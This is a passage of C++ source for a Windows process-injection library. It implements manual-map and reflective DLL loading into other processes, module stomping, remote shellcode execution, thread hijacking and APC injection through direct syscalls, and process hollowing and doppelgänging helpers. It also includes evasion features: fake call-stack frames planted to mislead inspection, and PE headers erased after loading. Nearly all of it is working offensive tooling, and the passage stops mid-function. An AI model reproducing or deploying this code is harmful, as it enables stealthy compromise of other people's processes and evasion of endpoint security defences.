        if (!ReadCString(localImage.data(), localImage.size(), desc->DllNameRVA, modName)) return false;
        HMODULE hMod = static_cast<HMODULE>(LocalLoadModule(NormalizeModuleName(modName.c_str())));
        if (!hMod) return false;
        if (desc->ModuleHandleRVA) {
            if (desc->ModuleHandleRVA + sizeof(HMODULE) > localImage.size()) return false;
            *reinterpret_cast<HMODULE*>(localImage.data() + desc->ModuleHandleRVA) = hMod;
        }
        if (!ResolveThunkTableLocal(hMod, localImage, desc->ImportNameTableRVA, desc->ImportAddressTableRVA)) {
            return false;
        }
    }
    return sawTerminator;
}

} // namespace

bool Injector::PrepareImageBuffer(MemoryManager& mm, const uint8_t* fileData, size_t fileSize,
                                  void* forcedBase,
                                  std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64& localNt,
                                  void*& remoteBase, bool& allocatedRemote,
                                  int importMode) {
    allocatedRemote = false;
    remoteBase = nullptr;
    localNt = nullptr;

    if (!fileData || fileSize < sizeof(IMAGE_DOS_HEADER)) return false;

    std::vector<uint8_t> fileBuf(fileData, fileData + fileSize);

    PEHeader header;
    try {
        header = ParsePE(fileBuf);
    } catch (const std::exception& e) {
        std::cerr << "[-] PE Parse error: " << e.what() << std::endl;
        return false;
    }

    PIMAGE_NT_HEADERS64 nt = header.nt_headers;
    size_t imageSize = nt->OptionalHeader.SizeOfImage;
    if (imageSize == 0 || imageSize > 0x10000000) return false; // 256 MiB cap

    if (forcedBase) {
        size_t hostSize = 0;
        if (!ReadRemoteImageSize(mm, forcedBase, hostSize) || imageSize > hostSize) {
            std::cerr << "[-] Payload larger than host module (" << imageSize
                      << " > " << hostSize << ")" << std::endl;
            return false;
        }
        remoteBase = forcedBase;
    }

    localImage.assign(imageSize, 0);
    try {
        MapSections(localImage, fileBuf, nt);
    } catch (const std::exception& e) {
        std::cerr << "[-] MapSections error: " << e.what() << std::endl;
        return false;
    }

    localNt = reinterpret_cast<PIMAGE_NT_HEADERS64>(
        localImage.data() + header.dos_header->e_lfanew);

    if (!remoteBase) {
        void* preferred = reinterpret_cast<void*>(localNt->OptionalHeader.ImageBase);
        remoteBase = mm.Alloc(imageSize, Protection::ReadWrite, preferred);
        if (!remoteBase) return false;
        allocatedRemote = true;
    }

    uintptr_t delta = reinterpret_cast<uintptr_t>(remoteBase) -
                      static_cast<uintptr_t>(localNt->OptionalHeader.ImageBase);

    if (!ApplyRelocations(localImage, localNt, delta)) {
        std::cerr << "[-] Relocation failed" << std::endl;
        return false;
    }

    if (importMode == 1) {
        if (!ResolveImportsLocalAslr(localImage, localNt)) {
            std::cerr << "[-] Local ASLR import resolution failed" << std::endl;
            return false;
        }
        if (!ResolveDelayImportsLocalAslr(localImage, localNt)) {
            std::cerr << "[-] Local ASLR delay-import resolution failed" << std::endl;
            return false;
        }
    } else if (importMode == 0) {
        if (!ResolveImportsRemote(mm, localImage, localNt)) {
            std::cerr << "[-] Import resolution failed" << std::endl;
            return false;
        }
        if (!ResolveDelayImportsRemote(mm, localImage, localNt)) {
            std::cerr << "[-] Delay-import resolution failed" << std::endl;
            return false;
        }
    }
    // importMode == 2: leave IAT unbound for the Windows loader

    localNt->OptionalHeader.ImageBase = reinterpret_cast<ULONGLONG>(remoteBase);
    return true;
}

bool Injector::PrepareImage(MemoryManager& mm, const std::string& dllPath, void* forcedBase,
                            std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64& localNt,
                            void*& remoteBase, bool& allocatedRemote,
                            int importMode) {
    std::ifstream file(dllPath, std::ios::binary | std::ios::ate);
    if (!file.is_open()) return false;

    std::streamsize fileSize = file.tellg();
    if (fileSize <= 0) return false;
    file.seekg(0, std::ios::beg);

    std::vector<uint8_t> fileBuf(static_cast<size_t>(fileSize));
    if (!file.read(reinterpret_cast<char*>(fileBuf.data()), fileSize)) return false;

    return PrepareImageBuffer(mm, fileBuf.data(), fileBuf.size(), forcedBase,
                              localImage, localNt, remoteBase, allocatedRemote, importMode);
}

bool Injector::ActivateImage(MemoryManager& mm, void* remoteBase,
                             std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64 localNt,
                             const MapOptions& opts) {
    size_t imageSize = localImage.size();

    if (opts.initSecurityCookie) {
        if (!InitSecurityCookie(localImage, localNt, remoteBase)) {
            std::cerr << "[-] Security cookie init failed" << std::endl;
            return false;
        }
    }

    // Host may be RX — lift to RW before the overwrite (module stomping)
    if (!mm.Protect(remoteBase, imageSize, Protection::ReadWrite)) {
        return false;
    }

    if (!mm.Write(remoteBase, localImage.data(), imageSize)) {
        return false;
    }

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(localNt);
    for (WORD i = 0; i < localNt->FileHeader.NumberOfSections; ++i) {
        size_t secSize = (std::max)(section[i].Misc.VirtualSize, section[i].SizeOfRawData);
        if (secSize == 0) continue;

        void* secAddr = static_cast<uint8_t*>(remoteBase) + section[i].VirtualAddress;
        if (!mm.Protect(secAddr, secSize, SectionProtection(section[i].Characteristics))) {
            return false;
        }
    }

    mm.Protect(remoteBase, localNt->OptionalHeader.SizeOfHeaders, Protection::ReadOnly);

    const bool tableOk = RegisterExceptionTable(mm, remoteBase, localNt);
    if (!tableOk) {
        std::cerr << "[-] RtlAddFunctionTable failed" << std::endl;
    }

    if (opts.registerVeh) {
        if (!RegisterVehFallback(mm, remoteBase, imageSize)) {
            if (!tableOk) {
                std::cerr << "[-] VEH fallback failed after RtlAddFunctionTable failure" << std::endl;
                return false;
            }
            std::cerr << "[-] VEH registration failed (continuing; function table OK)" << std::endl;
        }
    } else if (!tableOk) {
        return false;
    }

    if (!RunTlsCallbacks(mm, remoteBase, localImage, localNt)) {
        std::cerr << "[-] TLS callbacks failed" << std::endl;
        return false;
    }

    void* entry = nullptr;
    if (localNt->OptionalHeader.AddressOfEntryPoint != 0) {
        entry = static_cast<uint8_t*>(remoteBase) + localNt->OptionalHeader.AddressOfEntryPoint;
        if (!CallDllMain(mm, remoteBase, entry)) {
            std::cerr << "[-] DllMain returned FALSE or call failed" << std::endl;
            return false;
        }
    }

    if (opts.eraseHeaders) {
        if (!EraseHeaders(mm, remoteBase, localNt)) {
            std::cerr << "[-] EraseHeaders failed" << std::endl;
            return false;
        }
    }

    if (opts.outBase) *opts.outBase = remoteBase;
    if (opts.outEntry) *opts.outEntry = entry;
    return true;
}

bool Injector::WaitAndFreeStub(MemoryManager& mm, RemoteStub& stub, DWORD timeoutMs) {
    if (!stub.code) return false;

    if (stub.doneFlag) {
        const auto deadline = std::chrono::steady_clock::now() +
                              std::chrono::milliseconds(timeoutMs);
        bool signaled = false;
        while (std::chrono::steady_clock::now() < deadline) {
            ULONG_PTR v = 0;
            if (mm.Read(stub.doneFlag, &v, sizeof(v)) && v != 0) {
                signaled = true;
                break;
            }
            Sleep(5);
        }
        if (!signaled) return false;
    }

    mm.Dealloc(stub.code);
    if (stub.doneFlag) mm.Dealloc(stub.doneFlag);
    stub = {};
    return true;
}

bool Injector::FinishStub(MemoryManager& mm, RemoteStub& stub, RemoteStub* outStub, DWORD stubWaitMs) {
    if (outStub) {
        *outStub = stub;
        return true;
    }
    if (stubWaitMs == 0) {
        // Fire-and-forget: leak until process exit (explicit)
        return true;
    }
    return WaitAndFreeStub(mm, stub, stubWaitMs);
}

bool Injector::InjectManualMap(MemoryManager& mm, HANDLE hProcess, const std::string& dllPath,
                                const MapOptions& opts) {
    MemoryManager localMm(hProcess);
    MemoryManager& use = (hProcess && hProcess != mm.Process() && hProcess != GetCurrentProcess())
                             ? localMm : mm;
    std::vector<uint8_t> localImage;
    PIMAGE_NT_HEADERS64 localNt = nullptr;
    void* remoteBase = nullptr;
    bool allocated = false;

    if (!PrepareImage(use, dllPath, nullptr, localImage, localNt, remoteBase, allocated)) {
        if (allocated && remoteBase) use.Dealloc(remoteBase);
        return false;
    }

    if (!ActivateImage(use, remoteBase, localImage, localNt, opts)) {
        if (allocated && remoteBase) use.Dealloc(remoteBase);
        return false;
    }

    return true;
}

bool Injector::InjectReflective(MemoryManager& mm, HANDLE hProcess, const std::string& dllPath,
                                const MapOptions& opts) {
    MapOptions reflective = opts;
    reflective.eraseHeaders = true; // reflective API always strips PE headers
    return InjectManualMap(mm, hProcess, dllPath, reflective);
}

bool Injector::InjectReflectiveMemory(MemoryManager& mm, HANDLE hProcess,
                                       const void* dllBytes, size_t dllSize,
                                       const MapOptions& opts) {
    if (!dllBytes || dllSize == 0) return false;

    MapOptions reflective = opts;
    reflective.eraseHeaders = true;

    MemoryManager localMm(hProcess);
    MemoryManager& use = (hProcess && hProcess != mm.Process() && hProcess != GetCurrentProcess())
                             ? localMm : mm;
    std::vector<uint8_t> localImage;
    PIMAGE_NT_HEADERS64 localNt = nullptr;
    void* remoteBase = nullptr;
    bool allocated = false;

    if (!PrepareImageBuffer(use, static_cast<const uint8_t*>(dllBytes), dllSize, nullptr,
                            localImage, localNt, remoteBase, allocated)) {
        if (allocated && remoteBase) use.Dealloc(remoteBase);
        return false;
    }

    if (!ActivateImage(use, remoteBase, localImage, localNt, reflective)) {
        if (allocated && remoteBase) use.Dealloc(remoteBase);
        return false;
    }

    return true;
}

Result<void> Injector::SpoofStackEx(MemoryManager& mm, CONTEXT& ctx,
                                    const wchar_t* moduleName, size_t frameCount) {
    constexpr const char* kCtx = "Injector::SpoofStack";

    if (!moduleName || !moduleName[0])
        return Result<void>::Err(MakeError("moduleName is empty", kCtx));
    if (frameCount == 0 || frameCount > 16)
        return Result<void>::Err(MakeError("frameCount must be 1..16", kCtx));
    if (!ctx.Rsp)
        return Result<void>::Err(MakeError("CONTEXT.Rsp is null", kCtx));

    void* modBase = mm.GetRemoteModule(moduleName);
    if (!modBase)
        return Result<void>::Err(MakeError("spoof module not found in target", kCtx));

    IMAGE_DOS_HEADER dos{};
    if (!mm.Read(modBase, &dos, sizeof(dos)) || dos.e_magic != IMAGE_DOS_SIGNATURE)
        return Result<void>::Err(MakeError("failed to read spoof module DOS header", kCtx));

    IMAGE_NT_HEADERS64 nt{};
    if (!mm.Read(static_cast<uint8_t*>(modBase) + dos.e_lfanew, &nt, sizeof(nt)) ||
        nt.Signature != IMAGE_NT_SIGNATURE)
        return Result<void>::Err(MakeError("failed to read spoof module NT headers", kCtx));

    // Prefer .text; else first executable section
    IMAGE_SECTION_HEADER sections[96]{};
    WORD nsec = nt.FileHeader.NumberOfSections;
    if (nsec == 0 || nsec > 96)
        return Result<void>::Err(MakeError("invalid section count", kCtx));
    if (!mm.Read(static_cast<uint8_t*>(modBase) + dos.e_lfanew +
                     offsetof(IMAGE_NT_HEADERS64, OptionalHeader) +
                     nt.FileHeader.SizeOfOptionalHeader,
                 sections, nsec * sizeof(IMAGE_SECTION_HEADER)))
        return Result<void>::Err(MakeError("failed to read section headers", kCtx));

    DWORD textRva = 0, textSize = 0;
    for (WORD i = 0; i < nsec; ++i) {
        char name[9]{};
        std::memcpy(name, sections[i].Name, 8);
        const bool isText = std::strncmp(name, ".text", 5) == 0;
        const bool isExec = (sections[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
        if (isText || (textSize == 0 && isExec)) {
            textRva = sections[i].VirtualAddress;
            textSize = sections[i].Misc.VirtualSize
                           ? sections[i].Misc.VirtualSize
                           : sections[i].SizeOfRawData;
            if (isText) break;
        }
    }
    if (textSize == 0 || textSize > 16 * 1024 * 1024)
        return Result<void>::Err(MakeError("spoof module .text not found", kCtx));

    std::vector<uint8_t> text(textSize);
    if (!mm.Read(static_cast<uint8_t*>(modBase) + textRva, text.data(), textSize))
        return Result<void>::Err(MakeError("failed to read spoof module .text", kCtx));

    std::vector<uint64_t> rets;
    rets.reserve(frameCount);
    for (size_t i = 0; i + 5 <= text.size() && rets.size() < frameCount; ++i) {
        // near call rel32 — fallthrough looks like a legitimate return site
        if (text[i] == 0xE8) {
            const uint64_t fallthrough =
                reinterpret_cast<uint64_t>(static_cast<uint8_t*>(modBase) + textRva + i + 5);
            rets.push_back(fallthrough);
            i += 4;
        }
    }
    if (rets.size() < frameCount)
        return Result<void>::Err(MakeError("not enough call sites for fake frames", kCtx));

    const size_t stackBytes = frameCount * sizeof(uint64_t) + 0x20;
    uint64_t newRsp = (ctx.Rsp - stackBytes) & ~static_cast<uint64_t>(0xF);

    for (size_t i = 0; i < frameCount; ++i) {
        void* slot = reinterpret_cast<void*>(newRsp + i * sizeof(uint64_t));
        if (!mm.Write(slot, &rets[i], sizeof(uint64_t)))
            return Result<void>::Err(MakeError("failed to write fake stack frame", kCtx));
    }

    ctx.Rsp = newRsp;
    Logger::Instance().debug("SpoofStack planted " + std::to_string(frameCount) +
                             " fake frame(s)");
    return Result<void>::Ok();
}

bool Injector::SpoofStack(MemoryManager& mm, CONTEXT& ctx,
                          const wchar_t* moduleName, size_t frameCount) {
    auto r = SpoofStackEx(mm, ctx, moduleName, frameCount);
    if (!r) {
        Logger::Instance().warn(r.error().toString());
        return false;
    }
    return true;
}

Result<ULONG_PTR> Injector::ExecuteShellcodeEx(MemoryManager& mm, const void* code, size_t size,
                                               const ShellcodeOptions& opts) {
    constexpr const char* kCtx = "Injector::ExecuteShellcode";

    if (!code || size == 0)
        return Result<ULONG_PTR>::Err(MakeError("empty shellcode", kCtx));

    auto alloc = mm.AllocEx(size, Protection::ReadWrite);
    if (!alloc)
        return Result<ULONG_PTR>::Err(alloc.error());

    void* remote = alloc.value();
    auto wr = mm.WriteEx(remote, code, size);
    if (!wr) {
        mm.Dealloc(remote);
        return Result<ULONG_PTR>::Err(wr.error());
    }

    auto pr = mm.ProtectEx(remote, size, Protection::ExecuteRead);
    if (!pr) {
        mm.Dealloc(remote);
        return Result<ULONG_PTR>::Err(pr.error());
    }

    HANDLE hThread = mm.CreateThread(remote, reinterpret_cast<void*>(opts.argument));
    if (!hThread) {
        mm.Dealloc(remote);
        return Result<ULONG_PTR>::Err(MakeError("CreateThread failed", kCtx));
    }

    ULONG_PTR exitStatus = 0;
    if (opts.wait) {
        LARGE_INTEGER timeout{};
        // waitMs == 0 or INFINITE: wait forever (a 0 timeout would fail immediately).
        LARGE_INTEGER* timeoutPtr = nullptr;
        if (opts.waitMs != INFINITE && opts.waitMs != 0) {
            // Negative 100ns units = relative; convert ms
            timeout.QuadPart = -static_cast<LONGLONG>(opts.waitMs) * 10000LL;
            timeoutPtr = &timeout;
        }
        if (!mm.Wait(hThread, timeoutPtr)) {
            mm.Close(hThread);
            // Do not free: the thread may still be running.
            return Result<ULONG_PTR>::Err(MakeError("wait timed out", kCtx));
        }
        NTSTATUS st = 0;
        if (mm.ThreadExitStatus(hThread, &st))
            exitStatus = static_cast<ULONG_PTR>(st);
    }

    mm.Close(hThread);
    // Free only when the thread has finished (wait succeeded).
    if (opts.cleanup && opts.wait) mm.Dealloc(remote);

    return Result<ULONG_PTR>::Ok(exitStatus);
}

bool Injector::ExecuteShellcode(MemoryManager& mm, const void* code, size_t size,
                                const ShellcodeOptions& opts, ULONG_PTR* outExitCode) {
    auto r = ExecuteShellcodeEx(mm, code, size, opts);
    if (!r) {
        Logger::Instance().warn(r.error().toString());
        return false;
    }
    if (outExitCode) *outExitCode = r.value();
    return true;
}

bool Injector::InjectThreadHijack(MemoryManager& mm, HANDLE hProcess, void* remoteFn,
                                  ULONG_PTR a1, ULONG_PTR a2, ULONG_PTR a3,
                                  HANDLE hTargetThread,
                                  RemoteStub* outStub,
                                  DWORD stubWaitMs,
                                  bool spoofStack) {
    if (!remoteFn) return false;

    const bool ownsThread = (hTargetThread == nullptr);
    HANDLE hThread = hTargetThread ? hTargetThread : FindTargetThread(hProcess);
    if (!hThread) {
        std::cerr << "[-] FindTargetThread failed" << std::endl;
        return false;
    }

    RemoteStub stubInfo{};
    bool ok = false;

    do {
        ULONG prev = 0;
        if (mm.Syscall("NtSuspendThread", hThread, &prev) != 0) break;

        alignas(16) CONTEXT ctx{};
        ctx.ContextFlags = CONTEXT_FULL;
        if (mm.Syscall("NtGetContextThread", hThread, &ctx) != 0) {
            mm.Syscall("NtResumeThread", hThread, &prev);
            break;
        }

        void* doneFlag = mm.Alloc(sizeof(ULONG_PTR), Protection::ReadWrite);
        if (!doneFlag) {
            mm.Syscall("NtResumeThread", hThread, &prev);
            break;
        }
        ULONG_PTR zero = 0;
        if (!mm.Write(doneFlag, &zero, sizeof(zero))) {
            mm.Dealloc(doneFlag);
            mm.Syscall("NtResumeThread", hThread, &prev);
            break;
        }

        HijackCallStub stub{};
        stub.rcx = a1;
        stub.rdx = a2;
        stub.r8 = a3;
        stub.fn = reinterpret_cast<uint64_t>(remoteFn);
        stub.done = reinterpret_cast<uint64_t>(doneFlag);
        stub.rip = ctx.Rip;

        void* remoteCode = mm.Alloc(sizeof(stub), Protection::ReadWrite);
        if (!remoteCode) {
            mm.Dealloc(doneFlag);
            mm.Syscall("NtResumeThread", hThread, &prev);
            break;
        }

        if (!mm.Write(remoteCode, &stub, sizeof(stub)) ||
            !mm.Protect(remoteCode, sizeof(stub), Protection::ExecuteRead)) {
            mm.Dealloc(remoteCode);
            mm.Dealloc(doneFlag);
            mm.Syscall("NtResumeThread", hThread, &prev);
            break;
        }

        if (spoofStack) {
            if (!SpoofStack(mm, ctx, L"kernel32.dll", 2)) {
                Logger::Instance().warn("SpoofStack failed; continuing without spoof");
            }
        }

        ctx.ContextFlags = CONTEXT_CONTROL;
        ctx.Rip = reinterpret_cast<DWORD64>(remoteCode);
        if (mm.Syscall("NtSetContextThread", hThread, &ctx) != 0) {
            mm.Dealloc(remoteCode);
            mm.Dealloc(doneFlag);
            mm.Syscall("NtResumeThread", hThread, &prev);
            break;
        }

        if (mm.Syscall("NtResumeThread", hThread, &prev) != 0) {
            // Retry once: a failed resume leaves the thread suspended at remoteCode
            if (mm.Syscall("NtResumeThread", hThread, &prev) != 0) {
                mm.Dealloc(remoteCode);
                mm.Dealloc(doneFlag);
                break;
            }
        }

        stubInfo.code = remoteCode;
        stubInfo.doneFlag = doneFlag;
        stubInfo.codeSize = sizeof(stub);
        ok = true;
    } while (false);

    if (ownsThread) CloseHandle(hThread);
    if (!ok) return false;
    return FinishStub(mm, stubInfo, outStub, stubWaitMs);
}

bool Injector::InjectAPC(MemoryManager& mm, HANDLE hProcess, void* remoteFn,
                         ULONG_PTR a1, ULONG_PTR a2, ULONG_PTR a3,
                         HANDLE hTargetThread,
                         RemoteStub* outStub,
                         DWORD stubWaitMs) {
    if (!remoteFn) return false;

    const bool ownsThread = (hTargetThread == nullptr);
    HANDLE hThread = hTargetThread ? hTargetThread : FindTargetThread(hProcess);
    if (!hThread) {
        std::cerr << "[-] FindTargetThread failed" << std::endl;
        return false;
    }

    void* doneFlag = mm.Alloc(sizeof(ULONG_PTR), Protection::ReadWrite);
    if (!doneFlag) {
        if (ownsThread) CloseHandle(hThread);
        return false;
    }
    ULONG_PTR zero = 0;
    if (!mm.Write(doneFlag, &zero, sizeof(zero))) {
        mm.Dealloc(doneFlag);
        if (ownsThread) CloseHandle(hThread);
        return false;
    }

    ApcCallStub stub{};
    stub.rcx = a1;
    stub.rdx = a2;
    stub.r8 = a3;
    stub.fn = reinterpret_cast<uint64_t>(remoteFn);
    stub.done = reinterpret_cast<uint64_t>(doneFlag);

    void* remoteCode = mm.Alloc(sizeof(stub), Protection::ReadWrite);
    if (!remoteCode) {
        mm.Dealloc(doneFlag);
        if (ownsThread) CloseHandle(hThread);
        return false;
    }

    RemoteStub stubInfo{};
    bool ok = false;
    do {
        if (!mm.Write(remoteCode, &stub, sizeof(stub))) break;
        if (!mm.Protect(remoteCode, sizeof(stub), Protection::ExecuteRead)) break;

        NTSTATUS status = static_cast<NTSTATUS>(0xC0000002);
        try {
            status = mm.Syscall(
                "NtQueueApcThreadEx2",
                hThread,
                nullptr,
                reinterpret_cast<void*>(static_cast<uintptr_t>(kSpecialUserApc)),
                remoteCode,
                nullptr,
                nullptr,
                nullptr);
        } catch (const std::exception&) {
            status = static_cast<NTSTATUS>(0xC0000002);
        }

        if (status != 0) {
            status = mm.Syscall(
                "NtQueueApcThread",
                hThread,
                remoteCode,
                nullptr,
                nullptr,
                nullptr);
            if (status != 0) break;
            mm.Syscall("NtAlertThread", hThread);
        }

        stubInfo.code = remoteCode;
        stubInfo.doneFlag = doneFlag;
        stubInfo.codeSize = sizeof(stub);
        ok = true;
    } while (false);

    if (!ok) {
        mm.Dealloc(remoteCode);
        mm.Dealloc(doneFlag);
    }

    if (ownsThread) CloseHandle(hThread);
    if (!ok) return false;
    return FinishStub(mm, stubInfo, outStub, stubWaitMs);
}

bool Injector::InjectModuleStomp(MemoryManager& mm, HANDLE hProcess,
                                  const std::string& targetModuleName, const std::string& dllPath,
                                  const MapOptions& opts) {
    if (targetModuleName.empty() || dllPath.empty()) return false;

    MemoryManager localMm(hProcess);
    MemoryManager& use = (hProcess && hProcess != mm.Process() && hProcess != GetCurrentProcess())
                             ? localMm : mm;
    std::wstring hostName = NormalizeModuleName(targetModuleName.c_str());
    void* hostBase = use.GetRemoteModule(hostName.c_str());
    if (!hostBase) {
        hostBase = use.LoadRemoteModule(hostName.c_str());
    }
    if (!hostBase) {
        std::cerr << "[-] Host module not found / failed to load: " << targetModuleName << std::endl;
        return false;
    }

    std::vector<uint8_t> localImage;
    PIMAGE_NT_HEADERS64 localNt = nullptr;
    void* remoteBase = nullptr;
    bool allocated = false;

    if (!PrepareImage(use, dllPath, hostBase, localImage, localNt, remoteBase, allocated)) {
        return false;
    }

    if (allocated) {
        use.Dealloc(remoteBase);
        return false;
    }

    return ActivateImage(use, remoteBase, localImage, localNt, opts);
}

// ---------------------------------------------------------------------------
// Process Hollowing / Doppelgänging
// ---------------------------------------------------------------------------

namespace {

constexpr ULONG kPsInheritHandles = 4;
constexpr ULONG kSecImage = 0x1000000;
constexpr ULONG kSectionMapExecute = 0x8;
constexpr ULONG kTransactionAllAccess = 0xF00BF;
constexpr ULONG kRtlUserProcParamsNormalized = 1;

constexpr size_t kPebImageBaseOffset = 0x10;
constexpr size_t kPebProcessParamsOffset = 0x20;

struct ObjectAttributesLocal {
    ULONG Length;
    HANDLE RootDirectory;
    PVOID ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
};

struct CurDirLocal {
    UNICODE_STRING DosPath;
    HANDLE Handle;
};

// Full layout (SDK winternl truncates this). Only fields we rebase must be correct.
struct RtlUserProcessParametersFull {
    ULONG MaximumLength;
    ULONG Length;
    ULONG Flags;
    ULONG DebugFlags;
    HANDLE ConsoleHandle;
    ULONG ConsoleFlags;
    HANDLE StandardInput;
    HANDLE StandardOutput;
    HANDLE StandardError;
    CurDirLocal CurrentDirectory;
    UNICODE_STRING DllPath;
    UNICODE_STRING ImagePathName;
    UNICODE_STRING CommandLine;
    PVOID Environment;
    ULONG StartingX;
    ULONG StartingY;
    ULONG CountX;
    ULONG CountY;
    ULONG CountCharsX;
    ULONG CountCharsY;
    ULONG FillAttribute;
    ULONG WindowFlags;
    ULONG ShowWindowFlags;
    UNICODE_STRING WindowTitle;
    UNICODE_STRING DesktopInfo;
    UNICODE_STRING ShellInfo;
    UNICODE_STRING RuntimeData;
};

using RtlInitUnicodeString_t = void (NTAPI*)(PUNICODE_STRING, PCWSTR);
using RtlCreateProcessParametersEx_t = NTSTATUS (NTAPI*)(
    PVOID*, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING,
    PUNICODE_STRING, PVOID, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING,
    ULONG);
using RtlDestroyProcessParameters_t = NTSTATUS (NTAPI*)(PVOID);

void RebaseUStr(UNICODE_STRING& us, ULONG_PTR oldBase, ULONG_PTR newBase) {
    if (!us.Buffer) return;
    auto addr = reinterpret_cast<ULONG_PTR>(us.Buffer);
    if (addr >= oldBase) {
        us.Buffer = reinterpret_cast<PWSTR>(addr - oldBase + newBase);
    }
}

struct ProcessBasicInfoLocal {
    NTSTATUS ExitStatus;
    PVOID PebBaseAddress;
    ULONG_PTR AffinityMask;
    LONG BasePriority;
    ULONG_PTR UniqueProcessId;
    ULONG_PTR InheritedFromUniqueProcessId;
};

} // namespace

bool Injector::ReadFileBytes(const std::string& path, std::vector<uint8_t>& out) {
    std::ifstream file(path, std::ios::binary | std::ios::ate);
    if (!file.is_open()) return false;
    std::streamsize sz = file.tellg();
    if (sz <= 0) return false;
    file.seekg(0, std::ios::beg);
    out.resize(static_cast<size_t>(sz));
    return static_cast<bool>(file.read(reinterpret_cast<char*>(out.data()), sz));
}

bool Injector::WriteMappedExe(MemoryManager& mm, void* remoteBase,
                              std::vector<uint8_t>& localImage, PIMAGE_NT_HEADERS64 localNt) {
    if (!InitSecurityCookie(localImage, localNt, remoteBase)) return false;

    size_t imageSize = localImage.size();
    if (!mm.Protect(remoteBase, imageSize, Protection::ReadWrite)) return false;
    if (!mm.Write(remoteBase, localImage.data(), imageSize)) return false;

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(localNt);
    for (WORD i = 0; i < localNt->FileHeader.NumberOfSections; ++i) {
        size_t secSize = (std::max)(section[i].Misc.VirtualSize, section[i].SizeOfRawData);
        if (secSize == 0) continue;
        void* secAddr = static_cast<uint8_t*>(remoteBase) + section[i].VirtualAddress;
        if (!mm.Protect(secAddr, secSize, SectionProtection(section[i].Characteristics))) {
            return false;
        }
    }
    mm.Protect(remoteBase, localNt->OptionalHeader.SizeOfHeaders, Protection::ReadOnly);
    return true;
}

bool Injector::UpdatePebImageBase(MemoryManager& mm, void* peb, void* newBase) {
    if (!peb) return false;
    void* field = static_cast<uint8_t*>(peb) + kPebImageBaseOffset;
    return mm.Write(field, &newBase, sizeof(newBase));
}

bool Injector::SetupProcessParameters(MemoryManager& mm, void* peb, const std::wstring& imagePath) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return false;

    auto pInit = reinterpret_cast<RtlInitUnicodeString_t>(
        GetProcAddress(ntdll, "RtlInitUnicodeString"));
    auto pCreate = reinterpret_cast<RtlCreateProcessParametersEx_t>(
        GetProcAddress(ntdll, "RtlCreateProcessParametersEx"));
    auto pDestroy = reinterpret_cast<RtlDestroyProcessParameters_t>(
        GetProcAddress(ntdll, "RtlDestroyProcessParameters"));
    if (!pInit || !pCreate || !pDestroy) return false;

    UNICODE_STRING uImage{};
    UNICODE_STRING uCmd{};
    pInit(&uImage, imagePath.c_str());
    pInit(&uCmd, imagePath.c_str());

    PVOID paramsRaw = nullptr;
    NTSTATUS st = pCreate(&paramsRaw, &uImage, nullptr, nullptr, &uCmd,
                          nullptr, nullptr, nullptr, nullptr, nullptr,
                          kRtlUserProcParamsNormalized);
    if (st != 0 || !paramsRaw) return false;

    auto* params = static_cast<RtlUserProcessParametersFull*>(paramsRaw);
    const ULONG_PTR localBase = reinterpret_cast<ULONG_PTR>(params);
    const SIZE_T paramSize = params->MaximumLength;
    if (paramSize < sizeof(RtlUserProcessParametersFull) || paramSize > 0x100000) {
        pDestroy(paramsRaw);
        return false;
    }

    // The environment block is a separate heap allocation (not inside
    // paramSize) — snapshot it before pDestroy frees it.
    std::vector<uint8_t> envBytes;
    if (params->Environment) {
        const wchar_t* p = static_cast<const wchar_t*>(params->Environment);
        size_t chars = 0;
        while (p[chars] || p[chars + 1]) ++chars; // stop at double NUL
        chars += 2;
        envBytes.assign(reinterpret_cast<const uint8_t*>(p),
                        reinterpret_cast<const uint8_t*>(p) + chars * sizeof(wchar_t));
    }

    std::vector<uint8_t> copy(paramSize);
    std::memcpy(copy.data(), paramsRaw, paramSize);
    pDestroy(paramsRaw);

    void* remoteParams = mm.Alloc(paramSize, Protection::ReadWrite);
    if (!remoteParams) return false;

    void* remoteEnv = nullptr;
    if (!envBytes.empty()) {
        remoteEnv = mm.Alloc(envBytes.size(), Protection::ReadWrite);
        if (!remoteEnv) {
            mm.Dealloc(remoteParams);
            return false;
        }
        if (!mm.Write(remoteEnv, envBytes.data(), envBytes.size())) {
            mm.Dealloc(remoteEnv);
            mm.Dealloc(remoteParams);
            return false;
        }
    }

    const ULONG_PTR remoteBase = reinterpret_cast<ULONG_PTR>(remoteParams);
    auto& rp = *reinterpret_cast<RtlUserProcessParametersFull*>(copy.data());

    RebaseUStr(rp.CurrentDirectory.DosPath, localBase, remoteBase);
    RebaseUStr(rp.DllPath, localBase, remoteBase);
    RebaseUStr(rp.ImagePathName, localBase, remoteBase);
    RebaseUStr(rp.CommandLine, localBase, remoteBase);
    RebaseUStr(rp.WindowTitle, localBase, remoteBase);
    RebaseUStr(rp.DesktopInfo, localBase, remoteBase);
    RebaseUStr(rp.ShellInfo, localBase, remoteBase);
    RebaseUStr(rp.RuntimeData, localBase, remoteBase);
    rp.Environment = remoteEnv;

    if (!mm.Write(remoteParams, copy.data(), paramSize)) {
        if (remoteEnv) mm.Dealloc(remoteEnv);
        mm.Dealloc(remoteParams);
        return false;
    }

    void* pebParamsField = static_cast<uint8_t*>(peb) + kPebProcessParamsOffset;
    if (!mm.Write(pebParamsField, &remoteParams, sizeof(remoteParams))) {
        if (remoteEnv) mm.Dealloc(remoteEnv);
        mm.Dealloc(remoteParams);
        return false;
    }
    return true;
}

HANDLE Injector::CreateTransactedSection(const std::vector<uint8_t>& payload) {
    // Classic TxF-only helper. Returns nullptr when transactions are unavailable;
    // caller should fall back to ghostly hollowing (temp PE + ProcessHollow).
    if (payload.empty()) return nullptr;

    MemoryManager selfMm(GetCurrentProcess());
    wchar_t tempPath[MAX_PATH]{};
    wchar_t tempFile[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tempPath) ||
        !GetTempFileNameW(tempPath, L"qdm", 0, tempFile)) {
        return nullptr;
    }
    DeleteFileW(tempFile);

    ObjectAttributesLocal oa{};
    oa.Length = sizeof(oa);
